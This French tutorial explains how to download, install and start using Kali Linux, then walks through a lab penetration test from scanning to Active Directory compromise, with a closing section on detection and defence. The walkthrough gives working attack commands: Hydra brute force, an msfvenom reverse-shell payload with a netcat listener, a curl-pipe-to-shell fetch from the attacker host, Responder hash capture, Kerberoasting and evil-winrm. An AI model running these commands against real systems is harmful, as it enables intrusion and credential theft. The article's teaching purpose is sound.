---
title: "Kali Linux : téléchargement, installation et utilisation"
description: "Kali Linux : quelle version télécharger, comment l'installer sur PC, VirtualBox ou clé USB, et les commandes d'un test d'intrusion jusqu'à Active Directory."
image: /kali-linux-distribuzione-pentest-ethical-hacking.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags:
  - Kali Linux
  - Penetration Testing
  - Ethical Hacking
  - Offensive Security
  - Security Tools
slug: kali-linux
keyword: kali linux
ai_label: translated
---
Kali Linux est une distribution Linux gratuite, basée sur Debian et développée par Offensive Security pour les tests d'intrusion, l'analyse forensique et l'étude de la sécurité. Le plus simple pour commencer est la machine virtuelle déjà prête : vous la téléchargez, vous l'ouvrez dans VirtualBox ou VMware et vous vous connectez avec `kali` / `kali`. 2 Go de RAM suffisent pour le bureau, 8 Go valent mieux si vous utilisez Burp Suite. Les commandes ci-dessous valent pour Kali 2026.4, la dernière version au 31 décembre 2026.

## Qu'est-ce qu'on peut faire avec Kali Linux ?

Avec Kali Linux, on dispose de centaines d'outils de sécurité déjà configurés, réunis dans un seul système. Kali est née en 2013 après BackTrack, et elle est maintenue par l'organisation qui délivre les certifications OSCP, OSEP et OSWE. On s'en sert pour :

- tests d'intrusion de réseaux, d'applications web et de systèmes, avec l'autorisation du propriétaire ;
- évaluation de vulnérabilités, c'est-à-dire trouver et classer les faiblesses ;
- **analyse forensique et reverse engineering** de disques, de mémoire et de programmes ;
- **CTF et entraînement** sur des plateformes comme HackTheBox et TryHackMe.

Ce n'est pas un système pour tous les jours, et les développeurs le déconseillent à ceux qui ne connaissent pas Linux. Vous pouvez quand même commencer si vous l'utilisez en machine virtuelle et si vous apprenez d'abord les commandes Linux essentielles.

Trois choses à savoir tout de suite :

- **C'est légal** de l'installer et de l'utiliser. Attaquer les systèmes d'autrui sans permission est un délit : en France, c'est l'article 323-1 du code pénal qui s'applique.
- **Ça ne vous rend pas anonyme** : elle ne masque pas votre adresse IP.
- **Ça ne fait pas de vous un hacker** : choisir le bon outil et comprendre le résultat reste votre travail.

> Utilisez ces outils seulement sur vos propres systèmes, en laboratoire ou avec une autorisation écrite.

## Télécharger Kali Linux : quelle version choisir

Téléchargez l'image Kali Linux ISO ou la machine virtuelle uniquement depuis le [site officiel](https://www.kali.org/get-kali/). Si vous débutez, choisissez **Virtual Machines** ; pour l'installer sur un disque, prenez l'ISO **Installer**.

| Où vous voulez l'utiliser | Que télécharger | Ce qu'il faut savoir avant |
| --- | --- | --- |
| VirtualBox, VMware, Hyper-V | Virtual Machines | Le bon choix pour débuter |
| Disque du PC | ISO Installer 64 bits | Il faut 20 Go ; l'installation guidée efface le disque |
| Clé USB | ISO Live Boot | Au redémarrage, les modifications sont perdues si vous ne préparez pas la persistance |
| Windows, sans VirtualBox | Kali pour WSL | Pas d'attaques Wi-Fi |
| Mac avec puce Apple | ISO Installer ARM64 | Elle se lance dans une machine virtuelle, par exemple avec UTM |
| Raspberry Pi | Image ARM de votre modèle | Elle s'écrit sur une microSD d'au moins 16 Go |
| Téléphone Android | Kali NetHunter | Les fonctions dépendent du root |

Avant de l'utiliser, vérifiez que l'ISO est intègre. Sous Linux et macOS :

```bash
shasum -a 256 kali-linux-2026.4-installer-amd64.iso
```

Sous Windows :

```cmd
certutil -hashfile kali-linux-2026.4-installer-amd64.iso sha256
```

Le résultat doit être identique à l'empreinte indiquée sur le site. Si ne serait-ce qu'un caractère change, téléchargez de nouveau le fichier. Pour vérifier que la liste des empreintes vient bien de Kali, contrôlez aussi sa signature : avec la clé officielle déjà importée, `gpg --verify SHA256SUMS.gpg SHA256SUMS` doit répondre « Good signature ».

## Comment installer Kali Linux

### Kali Linux sur VirtualBox et VMware : la machine déjà prête

1. Extrayez l'archive téléchargée avec 7-Zip.
2. Dans VirtualBox, cliquez sur **Ajouter** et choisissez le fichier `.vbox`. Dans VMware, cliquez sur **Open a Virtual Machine** et choisissez le fichier `.vmx`.
3. Attribuez au moins 2 Go de RAM.
4. Démarrez et connectez-vous avec l'utilisateur `kali` et le mot de passe `kali`.
5. Créez un snapshot : si vous cassez quelque chose, vous revenez en arrière en une minute.

Si la machine ne démarre pas, activez la virtualisation (Intel VT-x ou AMD-V) dans le BIOS ; si l'écran pose problème, désactivez l'accélération 3D.

Pour les tests Wi-Fi en machine virtuelle, il faut un adaptateur USB qui prend en charge le mode moniteur et l'injection de paquets.

### Kali Linux live USB : la version portable sur clé USB

Il faut une clé d'au moins 8 Go, qui sera effacée. Ouvrez Etcher, choisissez l'ISO Live avec **Flash from file**, indiquez la clé avec **Select target** et cliquez sur **Flash!**. Puis redémarrez et choisissez la clé dans le menu de démarrage. Si l'ordinateur la refuse, désactivez Secure Boot dans les réglages du firmware.

Pour garder fichiers et réglages, il faut une partition de persistance, à créer à part ; ensuite, au démarrage, choisissez **Live USB Persistence**.

### Kali Linux sur Windows avec WSL

Ouvrez PowerShell en tant qu'administrateur :

```powershell
wsl --install --distribution kali-linux
```

Redémarrez l'ordinateur : au premier lancement, Kali vous demande de créer un utilisateur et un mot de passe. Le système est minimal, donc les outils s'ajoutent après, avec les métapaquets. Commencez par le terminal ; si vous voulez aussi le bureau, sur WSL 2 il y a Win-KeX :

```bash
sudo apt update
sudo apt install -y kali-win-kex
kex --win -s
```

### Kali Linux dans Docker

Si Docker est déjà installé, une commande ouvre un terminal Kali en quelques secondes :

```bash
docker run --tty --interactive kalilinux/kali-rolling
```

L'image est presque vide : à l'intérieur du conteneur, installez les outils dont vous avez besoin, par exemple `apt update && apt -y install kali-linux-headless`. C'est bien pour un test rapide depuis le terminal. Pour le bureau, le Wi-Fi ou un laboratoire complet, la machine virtuelle reste préférable.

### Installation sur disque et dual boot avec Windows

Sauvegardez d'abord vos fichiers ailleurs : une erreur sur les partitions peut tout effacer. Pour garder Windows aussi, désactivez le démarrage rapide, libérez au moins 20 Go et, dans l'Installer, choisissez l'option guidée qui utilise le plus grand espace contigu. Secure Boot doit être désactivé, car le noyau de Kali n'est pas signé. Quand la question sur GRUB apparaît, indiquez vous-même le disque : sans cette étape, Kali ne démarre pas.

### Kali Linux en français

Il n'existe pas d'ISO en français : avec l'Installer, choisissez la langue au premier écran. La langue du système et la disposition du clavier sont deux choix distincts. Dans la machine déjà prête, le clavier est américain ; pour le changer, par exemple pour passer en AZERTY, procédez ainsi :

```bash
sudo dpkg-reconfigure keyboard-configuration
sudo dpkg-reconfigure locales
```

Dans le second menu, sélectionnez `fr_FR.UTF-8`, puis redémarrez.

### Kali Linux sur Mac et MacBook Pro

Avec une puce Apple, créez une machine virtuelle dans UTM, choisissez **Virtualize** et utilisez l'ISO Installer ARM64. Avec un processeur Intel, il faut en revanche l'image 64 bits pour PC.

### Kali Linux sur Android et smartphone : NetHunter

| Édition | Ce qu'il faut | Ce que vous obtenez |
| --- | --- | --- |
| Rootless | Pas de root | Terminal, paquets de Kali et bureau |
| Lite | Téléphone rooté | En plus, l'application NetHunter et Metasploit avec base de données |
| Complète | Root et noyau pour votre modèle | En plus, injection Wi-Fi et attaques HID, dans lesquelles le téléphone se fait passer pour un clavier |

Commencez par l'édition Rootless, qui fonctionne sans root et ne fait pas perdre la garantie : les étapes sont dans la [documentation de NetHunter](https://www.kali.org/docs/nethunter/). Le root, lui, réduit les protections et peut faire perdre la garantie.

## Comment utiliser Kali Linux : les premiers pas

### Mot de passe par défaut de Kali Linux et mise à jour

Le mot de passe par défaut de Kali Linux, `kali`, est public : changez-le tout de suite, puis mettez le système à jour.

```bash
passwd
sudo apt update && sudo apt -y full-upgrade
```

Refaites la mise à jour régulièrement, mais pas pendant un test en cours. Pour savoir quelle version vous avez :

```bash
grep VERSION /etc/os-release
```

La 2026.4 est sortie le 24 décembre 2026 avec le noyau 7.2 et cinq nouveaux outils. Si vous avez déjà Kali, pas besoin d'une nouvelle ISO : la commande de mise à jour suffit.

### Installer les outils qui manquent

Un métapaquet installe tout un groupe d'outils. Sur WSL, commencez par celui par défaut :

```bash
sudo apt install -y kali-linux-default
```

Pour une seule catégorie, utilisez `kali-tools-web`, `kali-tools-passwords`, `kali-tools-wireless` ou `kali-tools-forensics`. Évitez `kali-linux-everything` : il prend beaucoup de place et ralentit chaque mise à jour.

## Outils Kali Linux : lequel utiliser à chaque étape

Partez de la question, pas de l'outil. L'ordre suit les étapes d'une attaque selon la Cyber Kill Chain.

- **Qu'est-ce qui est exposé ?** [Nmap](/fr/articles/nmap/) trouve hôtes et ports ; [Shodan](/fr/articles/shodan/) montre ce qui est déjà visible sur Internet.
- **Y a-t-il des vulnérabilités connues ?** OpenVAS et [Nessus](/fr/articles/nessus/) les cherchent avec des analyses automatiques ; les résultats doivent ensuite être vérifiés. Nessus n'est pas dans les dépôts de Kali : on le télécharge sur le site de Tenable.
- **L'application web est-elle sûre ?** [Burp Suite](/fr/articles/burp-suite/) sert à examiner et modifier les requêtes, SQLmap à vérifier les injections SQL.
- **Les mots de passe tiennent-ils ?** [Hashcat](/fr/articles/hashcat/) et John the Ripper travaillent sur les hash, Hydra teste les accès aux services réseau.
- **La vulnérabilité est-elle exploitable ?** Metasploit Framework regroupe exploits et payloads.
- **Que se passe-t-il sur le réseau ?** [Wireshark](/fr/articles/wireshark/) analyse le trafic ; Bettercap et Ettercap simulent une attaque man-in-the-middle en laboratoire.
- **Jusqu'où peut-on aller après l'accès ?** Impacket travaille sur les protocoles Windows ; NetExec, l'héritier de CrackMapExec, teste identifiants et droits sur de nombreux hôtes à la fois ; Ligolo-ng et ProxyChains atteignent les réseaux internes.
- **Que s'est-il passé sur une machine ?** Autopsy examine les disques, Volatility 3 la mémoire.
- **Que fait un binaire ?** Ghidra et GDB servent au reverse engineering.

## Commandes Kali Linux : un test d'intrusion pas à pas

Voici la chaîne complète, du premier contact jusqu'au réseau interne. `192.0.2.10` est la cible et `192.0.2.50` votre Kali : remplacez-les par vos adresses. Les bonnes machines de laboratoire sont les machines volontairement vulnérables, placées sur un réseau **Host-only** de VirtualBox, que personne ne peut atteindre de l'extérieur.

![De l'analyse au domaine](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDUxNCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtLYWxpIHwgTWFjaGluZSBjaWJsZSB8IENvbnRyw7RsZXVyIGRlIGRvbWFpbmUmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgU2NhbiBkZXMgcG9ydHMgZXQgc2VydmljZXMmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgRXhwbG9pdCBvdSBtb3QgZGUgcGFzc2UgdHJvdXbDqSZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBSZXZlcnNlIHNoZWxsJnF1b3Q7LCAmcXVvdDsxICZndDsgMyB8IERlbWFuZGUgZGVzIHRpY2tldHMmcXVvdDssICZxdW90OzMgJmd0OyAxIHwgSGFzaCDDoCB0ZXN0ZXIgYXZlYyBIYXNoY2F0JnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjUxNCIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTAwIiB4Mj0iMTAxLjMzMyIgeTI9IjUwMiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDAiIHgyPSIyODAiIHkyPSI1MDIiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjEwMCIgeDI9IjQ1OC42NjciIHkyPSI1MDIiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSI0My4yNjg5IiB5PSIxMTQiIHdpZHRoPSIyOTQuNzk2IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjEzNiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gU2NhbiBkZXMgcG9ydHMgZXQgc2VydmljZXM8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxNjMiIHgyPSIyNzYiIHkyPSIxNjMiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjU5LjA2MjEiIHk9IjE4NyIgd2lkdGg9IjI2My4yMDkiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMjA5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBFeHBsb2l0IG91IG1vdCBkZSBwYXNzZTwvdGV4dD4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIyMzIiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPnRyb3V2w6k8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIyNTkiIHgyPSIyNzYiIHkyPSIyNTkiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjEwMy4zNiIgeT0iMjgzIiB3aWR0aD0iMTc0LjYxMyIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIzMDUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIFJldmVyc2Ugc2hlbGw8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjMzMiIgeDI9IjEwNS4zMzMiIHkyPSIzMzIiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE2Mi40NTUiIHk9IjM1NiIgd2lkdGg9IjIzNS4wOSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjM3OCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gRGVtYW5kZSBkZXMgdGlja2V0czwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjQwNSIgeDI9IjQ1NC42NjciIHkyPSI0MDUiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjEzMS4wNjEiIHk9IjQyOSIgd2lkdGg9IjI5Ny44NzciIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI0NTEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjUuIEhhc2ggw6AgdGVzdGVyIGF2ZWMgSGFzaGNhdDwvdGV4dD4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjQ3OCIgeDI9IjEwNS4zMzMiIHkyPSI0NzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjEwMS4zMzMiIHk9IjY5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5LYWxpPC90ZXh0PgogIDxyZWN0IHg9IjE5OC42NjciIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI3NiIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI2OSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+TWFjaGluZSBjaWJsZTwvdGV4dD4KICA8cmVjdCB4PSIzNzcuMzMzIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkNvbnRyw7RsZXVyIGRlPC90ZXh0PgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjgxLjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPmRvbWFpbmU8L3RleHQ+Cjwvc3ZnPgo=)

### Scan : trouver machines, ports et services

```bash
# Machines allumées sur le réseau
sudo nmap -sn 192.0.2.0/24
# Tous les ports TCP, puis les détails des seuls ports ouverts
sudo nmap -p- -oA ports 192.0.2.10
sudo nmap -sC -sV -p 21,80,445 -oA services 192.0.2.10
# Exploits publics pour la version trouvée
searchsploit "vsftpd 2.3.4"
```

`-sV` reconnaît logiciel et version, `-sC` lance les scripts de base, `-oA` enregistre tout dans un fichier. Un résultat de searchsploit est une hypothèse : la distribution peut avoir déjà corrigé la faille sans changer le numéro de version. Les autres options sont dans le guide sur [Nmap](/fr/articles/nmap/).

### Attaque d'un site web

Cherchez d'abord les pages cachées, puis testez les paramètres. Les listes de mots se trouvent dans `/usr/share/seclists`, après `sudo apt install seclists`.

```bash
# Pages et dossiers cachés
ffuf -u http://192.0.2.10/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php,.bak -fc 404
# Fichiers dangereux et configurations faibles
nikto -host http://192.0.2.10
# Injection SQL : liste des bases de données, à partir d'une requête enregistrée avec Burp Suite
sqlmap -r request.txt --batch --dbs
```

Un `.bak` est souvent la copie d'un fichier PHP contenant le mot de passe de la base de données. Les tests à la main se font avec [Burp Suite](/fr/articles/burp-suite/) ; le reste est dans le guide sur SQLmap.

### Attaque des mots de passe

```bash
# La liste rockyou ne doit être extraite qu'une seule fois
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
# Tentatives de connexion SSH, quatre à la fois, arrêt au premier mot de passe correct
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -f ssh://192.0.2.10
# Hash déjà récupérés : la recherche se fait sur votre ordinateur
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

Hydra fait du bruit et peut bloquer des comptes : vérifiez d'abord la limite de tentatives. John et [Hashcat](/fr/articles/hashcat/), en revanche, travaillent sur votre ordinateur et la cible ne s'en rend pas compte.

### Exploit et reverse shell

Un **reverse shell** est un terminal de la cible qui se connecte à vous. Vous préparez le fichier, vous vous mettez en écoute et vous le faites exécuter sur la machine de laboratoire.

```bash
# Fichier pour Linux qui se connecte à votre Kali sur le port 4444
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.0.2.50 LPORT=4444 -f elf -o shell.elf
# Écoute sur votre Kali
nc -lvnp 4444
# Dossier courant accessible via le web, pour télécharger le fichier depuis la cible
python3 -m http.server 8000
```

Si la version trouvée a un module prêt, Metasploit s'occupe de tout : `msfconsole -q`, puis `search`, `use`, `set RHOSTS` et `run`.

### Élévation de privilèges : d'utilisateur à root

Une fois dedans, vous êtes presque toujours un utilisateur normal. Ces commandes, lancées sur la cible, cherchent le chemin pour devenir root :

```bash
# Qui vous êtes et ce que vous pouvez lancer en root
id
sudo -l
# Programmes qui s'exécutent avec les droits du propriétaire
find / -perm -4000 -type f 2>/dev/null
# Contrôle automatique : LinPEAS, téléchargé depuis votre Kali
curl http://192.0.2.50:8000/linpeas.sh | sh
```

LinPEAS s'installe avec `sudo apt install peass` et se trouve dans `/usr/share/peass/linpeas` : lancez le serveur web depuis ce dossier. Il signale en rouge et en jaune les pistes les plus probables.

### Windows et Active Directory

```bash
# Capture des hash NetNTLMv2 sur le réseau
sudo responder -I eth0 -v
# Dossiers partagés lisibles avec un utilisateur trouvé
nxc smb 192.0.2.0/24 -u user -p 'Password1' --shares
# Kerberoasting : tickets de service, à tester ensuite avec Hashcat
impacket-GetUserSPNs lab.local/user:'Password1' -dc-ip 192.0.2.20 -request
# Carte des chemins vers Domain Admin
bloodhound-python -d lab.local -u user -p 'Password1' -ns 192.0.2.20 -c All --zip
# Terminal distant, si l'utilisateur peut utiliser WinRM
evil-winrm -i 192.0.2.10 -u user -p 'Password1'
```

L'ordre est celui d'une vraie attaque : d'abord un utilisateur quelconque, puis les services avec des mots de passe faibles, enfin le chemin vers l'administrateur du domaine. Chaque étape a son guide : Responder, Impacket et NetExec, l'héritier de CrackMapExec.

Si depuis la machine prise on voit un autre réseau, Ligolo-ng ou ProxyChains vous y font accéder. À la fin, notez commande, heure et résultat : sans cela, impossible de rédiger le rapport.

## Comment détecter les attaques faites avec Kali et s'en défendre

On ne bloque pas Kali : on reconnaît ce que font ses outils, qui tournent aussi ailleurs.

| Attaque | Ce que vous voyez dans les logs | Première défense |
| --- | --- | --- |
| Scan | Une seule source touche beaucoup de ports ou d'hôtes | Réduire les services exposés et mettre à jour les autres |
| Brute force | Beaucoup de connexions échouées, puis une réussie | Authentification à plusieurs facteurs et limite de tentatives |
| Attaque web | Rafales de paramètres anormaux et d'erreurs | Corriger l'application et filtrer les requêtes |
| Man-in-the-middle | L'adresse MAC de la passerelle change | Dynamic ARP Inspection sur les switches |
| Capture de hash NTLM | Réponses LLMNR et NBT-NS inattendues | Désactiver les deux protocoles, exploités par Responder |

Centralisez les logs et testez les alertes avec une analyse autorisée : si rien ne se déclenche, la règle doit être corrigée. Pour vous entraîner côté défense, il existe **Kali Purple**, une ISO séparée avec des outils comme Suricata, Zeek et Elastic Security.

Protégez aussi votre Kali, qui contient des identifiants et des rapports. Cette commande affiche les ports en écoute et le programme qui les ouvre :

```bash
sudo ss -tulpn
```

## Questions fréquentes sur Kali Linux

### Puis-je utiliser Kali Linux comme système principal ?

Vous le pouvez, mais ce n'est pas recommandé : elle est faite pour les tests, pas pour l'usage quotidien. Gardez votre système et ouvrez Kali dans une machine virtuelle.

### Quelle est la différence entre Kali Linux et Ubuntu ?

Kali est faite pour préparer les certifications Offensive Security ou pour les tests d'intrusion, Ubuntu pour apprendre Linux. Parrot OS propose des outils similaires et se prête mieux à un usage général.

### 4 Go de RAM suffisent-ils pour Kali Linux ?

Pour la Live USB, oui. Pour une machine virtuelle, c'est peu, car elle les partage avec le système qui l'héberge.

### Les hackers utilisent-ils vraiment Kali ?

Elle est très utilisée pour les tests d'intrusion et la formation, mais elle n'est pas obligatoire : les mêmes outils tournent sur d'autres distributions.

### Faut-il savoir programmer ?

Pour débuter, non : il faut d'abord maîtriser le terminal et les réseaux. Bash et Python deviennent utiles pour automatiser un contrôle ou comprendre un exploit.

## Sources

- [Kali Linux : images officielles, installation et prérequis](https://www.kali.org/get-kali/)
- [Kali Linux : notes de version, public visé, utilisateurs et métapaquets](https://www.kali.org/docs/introduction/should-i-use-kali-linux/)
- [Kali NetHunter : éditions pour Android](https://www.kali.org/docs/nethunter/)
